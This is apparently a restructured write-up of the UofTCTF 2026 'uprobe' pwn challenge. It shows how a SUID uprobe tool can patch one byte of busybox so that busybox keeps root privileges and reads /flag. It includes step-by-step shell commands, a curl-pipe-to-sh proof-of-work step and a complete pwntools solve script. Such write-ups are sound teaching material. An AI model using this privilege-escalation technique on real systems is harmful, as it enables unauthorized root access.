# uprobe — Write up (14 solves)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-95BA4E9D778179A1`
> Repository: quocbao210/UofTCTF-2026-WriteUp
> Original path: UofTCTF/Pwn/uprobe/WRITEUP.md
> Source: https://github.com/quocbao210/UofTCTF-2026-WriteUp/blob/2fa6a29f1e60a85bdb174d9b7f10e5648166675d/UofTCTF/Pwn/uprobe/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** UofTCTF
**Difficulty:** 

## Description

At first glance this looks like an eBPF/uprobes demo: There’s a SUID root program, /usr/bin/uprobe-runner, that can attach a uprobe (userspace probe) to *any* binary at a user‑provided file offset. The provided BPF program just prints "UPROBE triggered!\n", which is a red herring: it’s not about the message. The real trick is: Registering a uprobe works by patching the target process’ code with an int3 breakpoint (0xCC) at the requested address. If a SUID root tool lets you choose where that patch happens, you effectively get a “write 1 byte (0xCC) anywhere in a mapped executable” primitive. That’s enough to break the security of other SUID programs (like busybox) and become root.

## Concept

/usr/bin/uprobe-runner runs as root (SUID) and lets an unprivileged user pick: the binary path the exact offset inside that binary So we can ask root to insert an int3 (0xCC) anywhere. That is already bad — but the key “pwn” trick is: If we choose an offset that is not the start of a real instruction, we can corrupt bytes that are used as data (like an immediate/displacement) of an instruction that *is* executed. If the uprobe is placed on a “fake instruction” address that is never actually executed, the 0xCC stays there and permanently changes the behavior of nearby real instructions.

## Objective

Read /flag (it is owned by root and has permissions ----------, so normal users can’t read it).

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Connecting (PoW + login)
- Connecting (PoW + login) (command 2)
- 1) Confirm the flag is protected
- 2) Find SUID binaries (things that run as root)

## Tools

curl, netcat, python, pwntools, objdump, file

## Phases

### analysis: Connecting (PoW + login)

The service is a jailed QEMU VM with a Proof‑of‑Work gate. 1) Connect: 2) You’ll see something like: Run the shown command locally, copy the output, and paste it as the solution. 3) The VM boots and shows: Login as ctf (no password).

```bash
nc {target_ip} 5000
```

**Expected:** buildroot login:

### analysis: Connecting (PoW + login) (command 2)

The service is a jailed QEMU VM with a Proof‑of‑Work gate. 1) Connect: 2) You’ll see something like: Run the shown command locally, copy the output, and paste it as the solution. 3) The VM boots and shows: Login as ctf (no password).

Documented artifact:
proof of work:
curl -sSfL https://pwn.red/pow | sh -s s.AAAnEA==.XXXXXXXXXXXX
solution:

**Expected:** buildroot login:

### flag_recovery: 1) Confirm the flag is protected

You should see permissions like ---------- and Permission denied.

```bash
ls -l /flag
cat /flag
```

### privilege_escalation: 2) Find SUID binaries (things that run as root)

You’ll see at least: /bin/busybox (SUID root) /usr/bin/uprobe-runner (SUID root)

```bash
find / -perm -4000 -type f 2>/dev/null
```

### analysis: 3) Why “just use busybox” doesn’t work

Even though /bin/busybox is SUID root, it drops privileges for safety, so you still can’t read /flag. Example: You’ll still get permission denied on /flag.

```bash
/bin/busybox id
/bin/busybox cat /flag
```

### analysis: Offline analysis (recommended)

If you have the challenge files locally (kernel+initramfs), extract busybox and disassemble it: In this build, you’ll find the key sequence around offset 0xde11: Interpretation: r12d holds a UID value. If r12d != 0, busybox will call setuid(r12d) and drop root. If r12d == 0, it *skips* that path and keeps root privileges.

```bash
objdump -d -M intel initramfs_root/bin/busybox | rg -n "getuid@plt|setuid@plt|bb948"
```

### analysis: Offline analysis (recommended) (command 2)

If you have the challenge files locally (kernel+initramfs), extract busybox and disassemble it: In this build, you’ll find the key sequence around offset 0xde11: Interpretation: r12d holds a UID value. If r12d != 0, busybox will call setuid(r12d) and drop root. If r12d == 0, it *skips* that path and keeps root privileges.

Documented artifact:
de11: 44 8b 25 30 db 0a 00    mov r12d, DWORD PTR [rip+0xadb30]  # bb948
de18: 45 85 e4                test r12d, r12d
de1b: 74 4e                   je  de6b  (skip dropping privs when r12d==0)
...
de66: e8 ...                  call setuid@plt   (drops to uid=r12d)

### analysis: Where to patch

The instruction at 0xde11 is: The last 4 bytes (30 db 0a 00) are the RIP‑relative displacement. If we change the first byte of that displacement from 0x30 to 0xCC, the instruction becomes: still a valid mov r12d, [rip+disp] but now it reads from a different global address, which (in this build) is 0 So r12d becomes 0, the test r12d, r12d is zero, and busybox skips privilege dropping. That byte we want to change is at: 0xde11 + 3 = 0xde14 So we want uprobe-runner to patch offset 0xde14 in /bin/bu

**Expected:** 44 8b 25 30 db 0a 00

### exploitation: Exploitation (step‑by‑step)

1) Start the uprobe patcher in the background (as ctf): This runs as root due to SUID and registers the probe (which inserts 0xCC at that offset). 2) Verify busybox now keeps root (note the euid=0): Expected output contains something like: 3) Read the flag: 4) (Optional) Kill the background uprobe-runner:

```bash
/usr/bin/uprobe-runner /bin/busybox 0xde14 >/tmp/ur.log 2>&1 &
```

**Expected:** uid=1000(ctf) gid=1000(ctf) euid=0(root) groups=1000(ctf)

### exploitation: Exploitation (step‑by‑step) (command 2)

1) Start the uprobe patcher in the background (as ctf): This runs as root due to SUID and registers the probe (which inserts 0xCC at that offset). 2) Verify busybox now keeps root (note the euid=0): Expected output contains something like: 3) Read the flag: 4) (Optional) Kill the background uprobe-runner:

```bash
/bin/busybox id
```

**Expected:** uid=1000(ctf) gid=1000(ctf) euid=0(root) groups=1000(ctf)

### exploitation: Exploitation (step‑by‑step) (command 3)

1) Start the uprobe patcher in the background (as ctf): This runs as root due to SUID and registers the probe (which inserts 0xCC at that offset). 2) Verify busybox now keeps root (note the euid=0): Expected output contains something like: 3) Read the flag: 4) (Optional) Kill the background uprobe-runner:

```bash
/bin/busybox cat /flag
```

**Expected:** uid=1000(ctf) gid=1000(ctf) euid=0(root) groups=1000(ctf)

### analysis: One-shot automation script (optional)

This script: solves the PoW using the exact curl | sh command they provide logs in as ctf applies the uprobe patch prints the flag Save as solve.py locally and run with Python 3:

```python
#!/usr/bin/env python3
from pwn import remote
import re
import subprocess
import time

HOST, PORT = "{target_ip}", 5000

def solve_pow(challenge: bytes) -> bytes:
    cmd = f"curl -sSfL https://pwn.red/pow | sh -s {challenge.decode()}"
    return subprocess.check_output(cmd, shell=True).strip()

io = remote(HOST, PORT)
banner = io.recvuntil(b"solution:")
m = re.search(rb"sh -s (\S+)", banner)
challenge = m.group(1)
io.sendline(solve_pow(challenge))

io.recvuntil(b"login:")
io.sendline(b"ctf")
io.recvuntil(b"$ ")

# Patch busybox privilege-drop logic
io.sendline(b"/usr/bin/uprobe-runner /bin/busybox 0xde14 >/tmp/ur.log 2>&1 &")
time.sleep(0.5)
io.recvuntil(b"$ ")

io.sendline(b"/bin/busybox cat /flag")
time.sleep(0.5)
print(io.recvuntil(b"$ ").decode(errors="replace"))
io.close()
```

## Source

- Repository: `quocbao210/UofTCTF-2026-WriteUp`
- Path: `UofTCTF/Pwn/uprobe/WRITEUP.md`
- Commit: `2fa6a29f1e60a85bdb174d9b7f10e5648166675d`
- URL: https://github.com/quocbao210/UofTCTF-2026-WriteUp/blob/2fa6a29f1e60a85bdb174d9b7f10e5648166675d/UofTCTF/Pwn/uprobe/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
